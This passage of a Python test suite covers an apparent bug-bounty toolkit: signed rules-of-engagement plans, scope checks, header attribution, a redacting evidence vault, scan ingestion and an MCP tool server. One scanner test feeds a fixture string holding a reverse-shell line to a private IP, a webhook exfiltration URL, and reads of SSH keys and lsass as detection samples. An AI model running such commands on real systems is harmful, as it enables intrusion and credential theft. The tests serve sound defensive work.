        rc, out, _ = run_main(trust.main, ["example"])
        self.assertIn("platform_program", json.loads(out))
        path = self.write_json("signals.json",
                               trust.EXAMPLES["platform_program"])
        rc, out, _ = run_main(trust.main, ["score", str(path)])
        self.assertEqual(json.loads(out)["band"], "trusted")
        rc, out, _ = run_main(trust.main, ["self-test"])
        self.assertEqual(rc, 0)
        self.assertIn("self-test PASS", out)
        rc, _, _ = run_main(trust.main, ["bogus"])
        self.assertEqual(rc, 2)


# ----------------------------------------------------------------------- opplan
class OpplanTests(TmpCase):
    def test_build_sign_verify_dispatch(self):
        scope = self.scope()
        result = opplan.build_opplan(
            "https://api.example.com", scope, goal="find idor",
            lanes=["recon", "idor", "custom-lane"],
            researcher_handle="jesse")
        self.assertTrue(result["ok"])
        plan = result["opplan"]
        tiers = {o["lane"]: o["tier"] for o in plan["objectives"]}
        self.assertEqual(tiers, {"recon": "eco", "idor": "standard",
                                 "custom-lane": "standard"})
        self.assertEqual(plan["roe"]["attribution"]["headers"]
                         ["X-Researcher"], "jesse")
        self.assertFalse(opplan.verify_roe(plan)["ok"])  # unsigned
        self.assertFalse(opplan.sign_roe(plan, "  ")["ok"])
        signed = opplan.sign_roe(plan, "owner")
        self.assertTrue(signed["ok"])
        self.assertTrue(opplan.verify_roe(plan)["ok"])
        packets = opplan.dispatch_packets(plan)
        self.assertEqual(len(packets["packets"]), 3)
        self.assertTrue(all("context_isolation" in p
                            for p in packets["packets"]))
        plan["roe"]["rate_per_sec"] = 500
        refused = opplan.verify_roe(plan)
        self.assertFalse(refused["ok"])
        self.assertIn("changed after approval", refused["reason"])
        self.assertFalse(opplan.dispatch_packets(plan)["ok"])

    def test_build_out_of_scope_and_unsigned_dispatch(self):
        scope = self.scope()
        refused = opplan.build_opplan("https://evil.test", scope)
        self.assertFalse(refused["ok"])
        self.assertIn("out of scope", refused["reason"])
        plan = opplan.build_opplan("https://example.com", scope)["opplan"]
        # Unsigned plans still dispatch (legacy), signed tampered do not.
        self.assertTrue(opplan.dispatch_packets(plan)["ok"])
        self.assertEqual(len(plan["objectives"]), len(opplan.LANE_TIER))

    def test_defend_loop_and_changed_verdicts(self):
        self.assertFalse(opplan.defend_loop({})["ok"])
        loop = opplan.defend_loop({"title": "IDOR", "impact": "x",
                                   "negative_control": "404",
                                   "fix": "check owner"})
        self.assertEqual(loop["loop"]["defend"]["fix"], "check owner")
        self.assertEqual(loop["loop"]["verify"]["status"], "pending")
        default_fix = opplan.defend_loop({"title": "IDOR"})
        self.assertIn("owner writes the fix",
                      default_fix["loop"]["defend"]["fix"])
        changed = opplan.changed_verdicts(
            {"a": "safe", "b": "vuln", "c": "safe"},
            {"a": "vuln", "b": "vuln", "d": "safe"})
        self.assertEqual(changed["changed_count"], 3)
        self.assertEqual(changed["total"], 4)
        self.assertEqual([c["case"] for c in changed["changed"]],
                         ["a", "c", "d"])

    def test_cli_plan_dispatch_defend(self):
        scope = self.scope()
        out = self.dir / "opplan.json"
        rc, text, _ = run_main(opplan.main, [
            "plan", "--target", "https://example.com",
            "--scope", str(scope), "--goal", "g", "--out", str(out)])
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(text)["objectives"],
                         len(opplan.LANE_TIER))
        rc, text, _ = run_main(opplan.main, ["dispatch", str(out)])
        self.assertTrue(json.loads(text)["ok"])
        finding = self.write_json("f.json", {"title": "IDOR"})
        rc, text, _ = run_main(opplan.main, ["defend", str(finding)])
        self.assertTrue(json.loads(text)["ok"])
        rc, text, _ = run_main(opplan.main, [
            "plan", "--target", "https://evil.test",
            "--scope", str(scope)])
        self.assertEqual(rc, 1)


# -------------------------------------------------------------- self fingerprint
class SelfFingerprintTests(TmpCase):
    def test_clean_attributed_headers(self):
        result = fingerprint.check_headers(
            {"User-Agent": "vulnexgg-probe/1", "X-Researcher": "jesse"})
        self.assertEqual(result["verdict"], "ok")
        self.assertTrue(result["attribution_present"])
        codes = {f["code"] for f in result["findings"]}
        self.assertEqual(codes, {"attribution-present", "identifiable-ua"})

    def test_fail_and_warn_findings(self):
        result = fingerprint.check_headers(
            {"User-Agent": "artex/1.0 sqlmap", "Cookie": "artifex=1",
             "X-Custom": "pentagi"})
        self.assertEqual(result["verdict"], "fail")
        codes = {f["code"] for f in result["findings"]}
        self.assertTrue({"framework-marker", "tool-default-ua",
                         "marker-cookie", "framework-header",
                         "no-attribution"} <= codes)
        empty = fingerprint.check_headers({})
        self.assertEqual(empty["verdict"], "warn")
        self.assertIn("no-user-agent",
                      {f["code"] for f in empty["findings"]})
        custom = fingerprint.check_headers(
            {"User-Agent": "probe", "X-Mine": "jesse"},
            attribution="X-Mine: jesse")
        self.assertTrue(custom["attribution_present"])

    def test_attribution_headers_handle_rules(self):
        headers = fingerprint.attribution_headers("jesse-1")
        self.assertEqual(headers["X-Researcher"], "jesse-1")
        for bad in ("", None, "has space", "semi;colon", "x" * 65):
            headers = fingerprint.attribution_headers(bad)
            self.assertNotIn("X-Researcher", headers, bad)
            self.assertEqual(headers["User-Agent"], "vulnexgg-probe/1")
        custom = fingerprint.attribution_headers("jesse", "X-Bug-Bounty")
        self.assertIn("X-Bug-Bounty", custom)

    def test_cli_file_and_flags(self):
        path = self.write_json("headers.json",
                               {"User-Agent": "vulnexgg-probe/1",
                                "X-Researcher": "jesse"})
        rc, out, _ = run_main(fingerprint.main, ["check", str(path)])
        self.assertEqual(rc, 0)
        rc, out, _ = run_main(fingerprint.main, [
            "check", "--ua", "nuclei/3.0",
            "--attribution", "X-Researcher: jesse"])
        self.assertEqual(json.loads(out)["verdict"], "warn")
        rc, out, _ = run_main(fingerprint.main,
                              ["check", "--ua", "hexstrike agent"])
        self.assertEqual(rc, 1)


# ------------------------------------------------------------ sandbox postexploit
class SandboxPostexploitTests(TmpCase):
    def test_scan_text_kinds(self):
        text = ("post https://discord.com/api/webhooks/1/fake\n"
                 "import pynput.keyboard\n"
                 "grab ImageGrab and pyperclip\n"
                 "bash -i >& /dev/tcp/10.0.0.1/4444\n"
                 "read ~/.ssh/id_rsa and lsass\n")
        kinds = {f["kind"] for f in sandbox.scan_text(text, "fixture")}
        self.assertTrue({"outbound-webhook", "keyboard-hook",
                         "screen-capture", "clipboard-watch",
                         "reverse-shell-shape",
                         "credential-store-read"} <= kinds)
        self.assertEqual(sandbox.scan_text("print('hi')"), [])

    def test_scan_tree_persistence_perms_and_big_file(self):
        root = self.dir / "fixture"
        (root / "cron.d").mkdir(parents=True)
        (root / "cron.d" / "job").write_text("* * * * * root id\n")
        writable = root / "open.txt"
        writable.write_text("hello")
        writable.chmod(0o666)
        setuid = root / "helper"
        setuid.write_text("binary-ish")
        setuid.chmod(0o4755)
        big = root / "big.log"
        big.write_bytes(b"x" * 300_000)
        result = sandbox.scan_tree(root)
        self.assertTrue(result["ok"])
        kinds = {f["kind"] for f in result["findings"]}
        self.assertIn("persistence-location", kinds)
        self.assertIn("world-writable", kinds)
        self.assertIn("setuid-file", kinds)
        self.assertEqual(result["finding_count"],
                         len(result["findings"]))
        self.assertFalse(sandbox.scan_tree(self.dir / "missing")["ok"])
        self.assertFalse(sandbox.scan_tree(writable)["ok"])

    def test_privilege_boundary_and_lab(self):
        risky = self.dir / "risky.sh"
        risky.write_text("#!/bin/sh\n")
        risky.chmod(0o777)
        safe = self.dir / "safe.sh"
        safe.write_text("#!/bin/sh\n")
        safe.chmod(0o755)
        result = sandbox.privilege_boundary(
            [str(risky), str(safe), str(self.dir / "gone")])
        self.assertEqual(result["risk_count"], 1)
        self.assertFalse(result["paths"][2]["exists"])
        lab = sandbox.lab_fixture()
        self.assertTrue(lab["ok"])
        self.assertGreaterEqual(len(lab["planted_findings"]), 2)
        self.assertEqual(lab["clean_findings"], [])

    def test_cli(self):
        rc, out, _ = run_main(sandbox.main, ["lab"])
        self.assertEqual(rc, 0)
        self.assertTrue(json.loads(out)["ok"])
        root = self.dir / "tree"
        root.mkdir()
        (root / "a.txt").write_text("clean")
        rc, out, _ = run_main(sandbox.main, ["scan-tree", str(root)])
        self.assertEqual(json.loads(out)["finding_count"], 0)
        rc, out, _ = run_main(sandbox.main,
                              ["scan-tree", str(self.dir / "gone")])
        self.assertEqual(rc, 1)


# ------------------------------------------------------------------------ vault
class VaultTests(TmpCase):
    def capture(self, name, content, *extra):
        src = self.dir / name
        if isinstance(content, bytes):
            src.write_bytes(content)
        else:
            src.write_text(content)
        vault_dir = self.dir / "vault"
        rc, out, err = run_main(vault.main, [
            "capture", str(src), "--vault", str(vault_dir), *extra])
        return rc, out, err, vault_dir

    def test_redact_masks(self):
        text, changed = vault.redact(
            "Authorization: Bearer abcdefgh12345678\n"
            "api_key=supersecretvalue\n"
            "Cookie: session=abc123; theme=dark\n"
            "token eyJabcdefgh.ijklmnop.qrstuvwx\n"
            "plain line")
        self.assertTrue(changed)
        self.assertNotIn("supersecretvalue", text)
        self.assertNotIn("abc123", text)
        self.assertIn("theme=[REDACTED]", text)
        self.assertIn("plain line", text)
        same, changed = vault.redact("nothing secret here")
        self.assertFalse(changed)
        self.assertEqual(same, "nothing secret here")
        self.assertTrue(vault.now_wib_iso().endswith("+07:00"))
        self.assertEqual(len(vault.sha256_hex(b"x")), 64)

    def test_safe_name_and_prepare_payload(self):
        self.assertEqual(vault.safe_name(" evidence.txt "), "evidence.txt")
        for bad in ("", ".", "..", "a/b.txt", "a\\b.txt",
                    "manifest.json", "sha256sums.txt", "x.tmp"):
            with self.assertRaises(ValueError):
                vault.safe_name(bad)
        payload, kind, changed = vault.prepare_payload(
            b"password=hunter2\n")
        self.assertEqual((kind, changed), ("text", True))
        self.assertNotIn(b"hunter2", payload)
        payload, kind, changed = vault.prepare_payload(b"\x00\x01\x02")
        self.assertEqual((kind, changed), ("binary", False))
        payload, kind, _ = vault.prepare_payload(b"\xff\xfe\xfd")
        self.assertEqual(kind, "binary")

    def test_capture_list_verify_roundtrip(self):
        rc, out, _, vault_dir = self.capture(
            "response.txt", "api_key=supersecretvalue\nbody\n",
            "--note", "token=should-not-stay")
        self.assertEqual(rc, 0)
        self.assertIn("secrets redacted", out)
        stored = (vault_dir / "response.txt").read_text()
        self.assertNotIn("supersecretvalue", stored)
        manifest = json.loads((vault_dir / "manifest.json").read_text())
        self.assertNotIn("should-not-stay",
                         manifest["entries"][0]["note"])
        rc, out, _ = run_main(vault.main,
                              ["list", "--vault", str(vault_dir)])
        self.assertIn("1 capture(s)", out)
        self.assertIn("redacted", out)
        rc, out, _ = run_main(vault.main,
                              ["list", "--vault", str(vault_dir),
                               "--json"])
        self.assertEqual(json.loads(out)[0]["name"], "response.txt")
        rc, out, _ = run_main(vault.main,
                              ["verify", "--vault", str(vault_dir)])
        self.assertEqual(rc, 0)
        self.assertIn("VERIFY OK", out)
        sums = (vault_dir / "sha256sums.txt").read_text()
        self.assertIn("response.txt", sums)

    def test_capture_write_once_and_bad_inputs(self):
        rc, _, _, vault_dir = self.capture("a.txt", "one")
        self.assertEqual(rc, 0)
        rc, _, err, _ = self.capture("a.txt", "two")
        self.assertEqual(rc, 2)
        self.assertIn("write-once", err)
        self.assertEqual((vault_dir / "a.txt").read_text(), "one")
        rc, _, err = run_main(vault.main, [
            "capture", str(self.dir / "missing.txt"),
            "--vault", str(vault_dir)])
        self.assertEqual(rc, 2)
        src = self.dir / "b.txt"
        src.write_text("x")
        rc, _, err = run_main(vault.main, [
            "capture", str(src), "--vault", str(vault_dir),
            "--name", "../escape.txt"])
        self.assertEqual(rc, 2)
        # File present but unknown to manifest still refuses (xb).
        (vault_dir / "orphan.txt").write_text("orphan")
        orphan = self.dir / "orphan.txt"
        orphan.write_text("new")
        rc, _, err = run_main(vault.main, [
            "capture", str(orphan), "--vault", str(vault_dir)])
        self.assertEqual(rc, 2)
        self.assertIn("already exists", err)
        with mock.patch.object(vault, "MAX_CAPTURE_BYTES", 2):
            rc, _, err, _ = self.capture("big.txt", "12345")
        self.assertEqual(rc, 2)
        self.assertIn("capture cap", err)

    def test_verify_detects_tamper_missing_extra_sums(self):
        _, _, _, vault_dir = self.capture("a.txt", "original")
        (vault_dir / "a.txt").write_text("tampered!")
        rc, out, _ = run_main(vault.main,
                              ["verify", "--vault", str(vault_dir)])
        self.assertEqual(rc, 1)
        self.assertIn("VERIFY FAILED", out)
        (vault_dir / "a.txt").unlink()
        rc, out, _ = run_main(vault.main,
                              ["verify", "--vault", str(vault_dir)])
        self.assertIn("MISSING from vault", out)
        _, _, _, _ = self.capture("b.txt", "bee")
        (vault_dir / "extra.txt").write_text("extra")
        (vault_dir / "sha256sums.txt").write_text("0" * 64 + "  b.txt\n")
        rc, out, _ = run_main(vault.main,
                              ["verify", "--vault", str(vault_dir)])
        self.assertEqual(rc, 1)
        self.assertIn("disagrees with manifest", out)
        self.assertIn("not in manifest", out)

    def test_manifest_errors_and_missing_vault(self):
        vault_dir = self.dir / "vault"
        vault_dir.mkdir()
        (vault_dir / "manifest.json").write_text("{broken")
        with self.assertRaisesRegex(ValueError, "does not parse"):
            vault.load_manifest(vault_dir)
        (vault_dir / "manifest.json").write_text('{"entries": {}}')
        with self.assertRaisesRegex(ValueError, "no 'entries' list"):
            vault.load_manifest(vault_dir)
        rc, _, _ = run_main(vault.main,
                            ["list", "--vault", str(vault_dir)])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(vault.main,
                            ["verify", "--vault", str(self.dir / "gone")])
        self.assertEqual(rc, 2)
        fresh = vault.load_manifest(self.dir / "fresh")
        self.assertEqual(fresh["entries"], [])
        args = vault.parse_args(["verify", "--vault", "v"])
        self.assertEqual(args.command, "verify")


# ------------------------------------------------------------------- artex delta
class ArtexDeltaTests(TmpCase):
    def test_redact_and_fingerprint(self):
        clean = delta.redact({"api_key": "x", "nested": [
            {"Authorization": "Bearer abc"}, "Bearer xyz123"],
            "count": 3})
        self.assertEqual(clean["api_key"], "[REDACTED]")
        self.assertEqual(clean["nested"][0]["Authorization"],
                         "[REDACTED]")
        self.assertEqual(clean["nested"][1], "Bearer [REDACTED]")
        self.assertEqual(clean["count"], 3)
        a = delta.fingerprint({"class": "IDOR", "host": "h",
                               "url": "https://h/invoices/12"})
        b = delta.fingerprint({"class": "idor", "host": "h",
                               "url": "https://h/invoices/99"})
        self.assertEqual(a, b)  # id templated away
        c = delta.fingerprint({"class": "idor", "host": "h",
                               "path_template": "/invoices/{id}"})
        self.assertNotEqual(a, c)

    def test_ingest_all_tools(self):
        nmap = ('<nmaprun><host><address addr="10.0.0.1"/>'
                '<ports><port protocol="tcp" portid="443">'
                '<state state="open"/><service name="https"/></port>'
                '<port protocol="tcp" portid="22">'
                '<state state="closed"/><service name="ssh"/></port>'
                '</ports></host></nmaprun>')
        result = delta.ingest_scan("nmap", nmap)
        self.assertEqual(result["assets"],
                         [{"host": "10.0.0.1", "port": 443,
                           "protocol": "tcp", "service": "https"}])
        nuclei = json.dumps({
            "template-id": "exposed-panel",
            "matched-at": "https://api.example.com/admin",
            "info": {"severity": "high", "name": "Panel"}})
        result = delta.ingest_scan("nuclei", nuclei + "\n\n")
        self.assertEqual(result["findings"][0]["host"], "api.example.com")
        self.assertIn("fingerprint", result["findings"][0])
        httpx = json.dumps({"url": "https://example.com",
                            "status_code": 200, "title": "Home",
                            "tech": ["nginx"]})
        result = delta.ingest_scan("httpx", httpx)
        self.assertEqual(result["assets"][0]["status"], 200)
        ffuf = json.dumps({"results": [
            {"url": "https://example.com/admin", "status": 403,
             "length": 12}]})
        result = delta.ingest_scan("ffuf", ffuf)
        self.assertEqual(result["counts"]["assets"], 1)
        self.assertFalse(delta.ingest_scan("zap", "")["ok"])

    def test_har_roundtrip_redacts(self):
        har = {"log": {"entries": [{
            "request": {"method": "GET",
                        "url": "https://api.example.com/me",
                        "headers": [{"name": "Authorization",
                                     "value": "Bearer secret"}]},
            "response": {"status": 200,
                         "content": {"text": "hello"}}}]}}
        imported = delta.har_import(json.dumps(har))
        self.assertEqual(imported["count"], 1)
        exchange = imported["exchanges"][0]
        self.assertEqual(exchange["headers"]["Authorization"],
                         "[REDACTED]")
        exported = delta.har_export([exchange])
        entry = exported["log"]["entries"][0]
        self.assertEqual(entry["response"]["status"], 200)
        self.assertEqual(entry["request"]["method"], "GET")
        again = delta.har_import(json.dumps(exported))
        self.assertEqual(again["exchanges"][0]["response_body"], "hello")

    def test_repeater_scope_and_replay(self):
        scope = self.scope()
        refused = delta.repeater(
            {"method": "GET", "url": "https://evil.test/x"}, scope)
        self.assertFalse(refused["ok"])
        seen = {}

        class Resp:
            status = 200

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def read(self):
                return b"victim invoice"

        def fake_open(request, timeout=10):
            seen["url"] = request.full_url
            seen["headers"] = dict(request.header_items())
            return Resp()

        exchange = {"method": "GET",
                    "url": "https://api.example.com/invoices/1",
                    "headers": {"X-Old": "1"}, "status": 404,
                    "response_body": "missing"}
        with mock.patch.object(delta.urllib.request, "urlopen",
                               side_effect=fake_open):
            result = delta.repeater(
                exchange, scope,
                identity_headers={"X-Researcher": "jesse"},
                mutations={"/1": "/2"})
        self.assertTrue(result["ok"])
        self.assertTrue(result["differs_from_recorded"])
        self.assertTrue(seen["url"].endswith("/invoices/2"))
        err = urllib.error.HTTPError("u", 403, "no", {},
                                     io.BytesIO(b"denied"))
        with mock.patch.object(delta.urllib.request, "urlopen",
                               side_effect=err):
            result = delta.repeater(exchange, scope)
        self.assertEqual(result["status"], 403)

    def test_auth_matrix_triage_frontier(self):
        exchanges = [
            {"identity": "alice", "method": "GET",
             "url": "https://h/invoices/1", "status": 200},
            {"identity": "anon", "method": "GET",
             "url": "https://h/invoices/2", "status": 200},
            {"identity": "bob", "method": "GET",
             "url": "https://h/admin", "status": 403},
            {"identity": "alice", "method": "GET",
             "url": "https://h/admin", "status": 200},
        ]
        matrix = delta.auth_matrix(exchanges)
        notes = {f["note"] for f in matrix["flags"]}
        self.assertIn("anonymous reaches an authenticated endpoint",
                      notes)
        self.assertIn("access differs by identity; verify owner "
                      "boundary", notes)
        findings = [
            {"class": "idor", "host": "a", "root_cause": "no owner check",
             "negative_control": "404", "evidence_hash": "x"},
            {"class": "idor", "host": "b", "root_cause": "no owner check"},
        ]
        triage = delta.finding_triage(
            findings, rejected=[{"fingerprint": "nope"}])
        self.assertEqual(triage["systemic"][0]["instances"], 2)
        self.assertEqual(findings[0]["proof_score"], 2)
        self.assertFalse(findings[0]["previously_rejected"])
        frontier = delta.coverage_frontier(
            [{"url": "https://h/api/pay", "status": 200},
             {"host": "h2"}],
            [{"url": "https://h/api/pay", "method": "GET"}])
        self.assertEqual(frontier["total"], 7)
        self.assertEqual(frontier["frontier"][0]["url"],
                         "https://h/api/pay")
        self.assertGreater(frontier["frontier"][0]["score"], 3)

    def test_noise_governor_clean_room_checkpoint(self):
        state = self.dir / "noise.json"
        governor = delta.NoiseGovernor(state, per_host_per_minute=2)
        self.assertTrue(governor.allow("h", now=1000.0)["ok"])
        self.assertTrue(governor.allow("h", now=1000.0)["ok"])
        denied = governor.allow("h", now=1000.0)
        self.assertFalse(denied["ok"])
        self.assertTrue(governor.allow("h", now=1060.0)["ok"])
        reloaded = delta.NoiseGovernor(state, per_host_per_minute=2)
        self.assertIn("h", reloaded.state)
        plan = delta.clean_room_retest({"class": "idor", "host": "h"})
        self.assertIn("still-reproducible", plan["verdicts"])
        cp = delta.checkpoint({"token": "secret", "phase": "hunt"})
        self.assertEqual(cp["state"]["token"], "[REDACTED]")
        self.assertEqual(len(cp["sha256"]), 64)

    def test_cli_ingest_har_triage_frontier(self):
        scan = self.dir / "scan.jsonl"
        scan.write_text(json.dumps({
            "template-id": "x", "matched-at": "https://example.com/a",
            "info": {"severity": "low", "name": "X"}}))
        rc, out, _ = run_main(delta.main,
                              ["ingest", "nuclei", str(scan)])
        self.assertEqual(json.loads(out)["counts"]["findings"], 1)
        rc, out, _ = run_main(delta.main, ["ingest", "zap", str(scan)])
        self.assertEqual(rc, 1)
        har = self.write_json("in.har", {"log": {"entries": []}})
        rc, out, _ = run_main(delta.main, ["har-import", str(har)])
        self.assertEqual(json.loads(out)["count"], 0)
        findings = self.write_json("f.json", [{"class": "idor"}])
        rc, out, _ = run_main(delta.main, ["triage", str(findings)])
        self.assertEqual(json.loads(out)["unique"], 1)
        assets = self.write_json("a.json", [{"host": "h"}])
        tested = self.write_json("t.json", [])
        rc, out, _ = run_main(delta.main,
                              ["frontier", str(assets), str(tested)])
        self.assertEqual(json.loads(out)["total"], 4)


# ------------------------------------------------------------------- mcp server
class McpServerTests(TmpCase):
    def call(self, name, arguments=None, mid=1):
        return mcp.handle({"method": "tools/call", "id": mid,
                           "params": {"name": name,
                                      "arguments": arguments or {}}})

    def payload(self, reply):
        return json.loads(reply["result"]["content"][0]["text"])

    def test_initialize_ping_list_unknown(self):
        init = mcp.handle({"method": "initialize", "id": 1})
        self.assertEqual(init["result"]["serverInfo"]["name"],
                         "vulnexgg")
        self.assertEqual(mcp.handle({"method": "ping", "id": 2})
                         ["result"], {})
        tools = mcp.handle({"method": "tools/list", "id": 3})
        names = [t["name"] for t in tools["result"]["tools"]]
        self.assertIn("scope_check", names)
        self.assertNotIn("submit", names)
        self.assertEqual(len(names), len(mcp.TOOLS))
        unknown_tool = self.call("submit_finding")
        self.assertEqual(unknown_tool["error"]["code"], -32602)
        unknown_method = mcp.handle({"method": "bogus", "id": 9})
        self.assertEqual(unknown_method["error"]["code"], -32601)
        self.assertIsNone(mcp.handle({"method": "notifications/x"}))

    def test_tool_calls_real_logic(self):
        scope = self.scope()
        reply = self.call("scope_check",
                          {"target": "https://example.com",
                           "scope_file": str(scope)})
        self.assertFalse(reply["result"]["isError"])
        self.assertTrue(self.payload(reply)["in_scope"])
        reply = self.call("budget_check", {"usage": {"tokens": 10}})
        self.assertEqual(self.payload(reply)["state"], "ok")
        reply = self.call("fp_classify",
                          {"finding": {"title": "scanner pattern match"}})
        self.assertEqual(self.payload(reply)["cause"],
                         "scanner_pattern_match")
        reply = self.call("attack_path_label", {"steps": [
            {"step": "s", "evidence": [{"kind": "fact", "ref": "f"}]}]})
        self.assertEqual(self.payload(reply)["label"],
                         "evidence-backed")
        reply = self.call("fuzz_triage",
                          {"log_text": fuzz.SAMPLE_ASAN,
                           "reachable": "file"})
        self.assertEqual(self.payload(reply)["band"], "core")
        reply = self.call("program_trust_score",
                          {"signals": trust.EXAMPLES["platform_program"]})
        self.assertEqual(self.payload(reply)["band"], "trusted")
        reply = self.call("privacy_tokenize",
                          {"text": "host api.example.org"})
        self.assertIn("<host-1>", self.payload(reply)["text"])

    def test_tool_error_surfaces_not_crashes(self):
        reply = self.call("multi_model_review",
                          {"verdicts": [{"valid": True,
                                         "severity": "low"}]})
        self.assertTrue(reply["result"]["isError"])
        self.assertIn("at least two",
                      reply["result"]["content"][0]["text"])
        reply = self.call("scope_check", {})  # missing required args
        self.assertTrue(reply["result"]["isError"])

    def test_roe_enforcement(self):
        self.assertTrue(mcp.enforce_roe({})["ok"])
        scope = self.scope()
        plan = opplan.build_opplan("https://example.com", scope)["opplan"]
        unsigned = mcp.enforce_roe({"_roe_plan": plan})
        self.assertFalse(unsigned["ok"])
        opplan.sign_roe(plan, "owner")
        self.assertTrue(mcp.enforce_roe({"_roe_plan": plan})["ok"])
        plan["roe"]["rate_per_sec"] = 999
        reply = self.call("budget_check",
                          {"_roe_plan": plan, "usage": {}})
        self.assertTrue(reply["result"]["isError"])
        self.assertIn("changed after approval",
                      reply["result"]["content"][0]["text"])
        # RoE file env: unreadable and signed variants.
        with mock.patch.dict(os.environ,
                             {"VULNEXGG_ROE_FILE":
                              str(self.dir / "gone.json")}):
            self.assertFalse(mcp.enforce_roe({})["ok"])
        plan2 = opplan.build_opplan("https://example.com", scope)["opplan"]
        opplan.sign_roe(plan2, "owner")
        roe_file = self.write_json("roe.json", plan2)
        with mock.patch.dict(os.environ,
                             {"VULNEXGG_ROE_FILE": str(roe_file)}):
            self.assertTrue(mcp.enforce_roe({})["ok"])

    def test_auto_pentest_actions(self):
        scope = self.scope("127.0.0.1\n")
        state = str(self.dir / "auto.json")
        result = mcp._auto_pentest({
            "action": "init", "state": state,
            "target": "http://127.0.0.1", "scope_file": str(scope),
            "workdir": str(self.dir / "work")})
        self.assertTrue(result["ok"])
        self.assertTrue(mcp._auto_pentest(
            {"action": "status", "state": state})["ok"])
        self.assertFalse(mcp._auto_pentest(
            {"action": "report", "state": state})["ok"])
        self.assertFalse(mcp._auto_pentest(
            {"action": "explode", "state": state})["ok"])
        with mock.patch.object(auto, "run",
                               return_value={"ok": True}) as run:
            self.assertTrue(mcp._auto_pentest(
                {"action": "run", "state": state,
                 "approve_mutating": True})["ok"])
        run.assert_called_once_with(state, True)

    def test_main_stdio_loop(self):
        lines = "\n".join([
            json.dumps({"method": "ping", "id": 1}),
            "not json",
            "",
            json.dumps({"method": "notifications/x"}),
            json.dumps({"method": "initialize", "id": 2}),
        ]) + "\n"
        out = io.StringIO()
        with mock.patch.object(sys, "stdin", io.StringIO(lines)), \
                contextlib.redirect_stdout(out):
            mcp.main()
        replies = [json.loads(line)
                   for line in out.getvalue().splitlines()]
        self.assertEqual([r["id"] for r in replies], [1, 2])


if __name__ == "__main__":
    unittest.main()
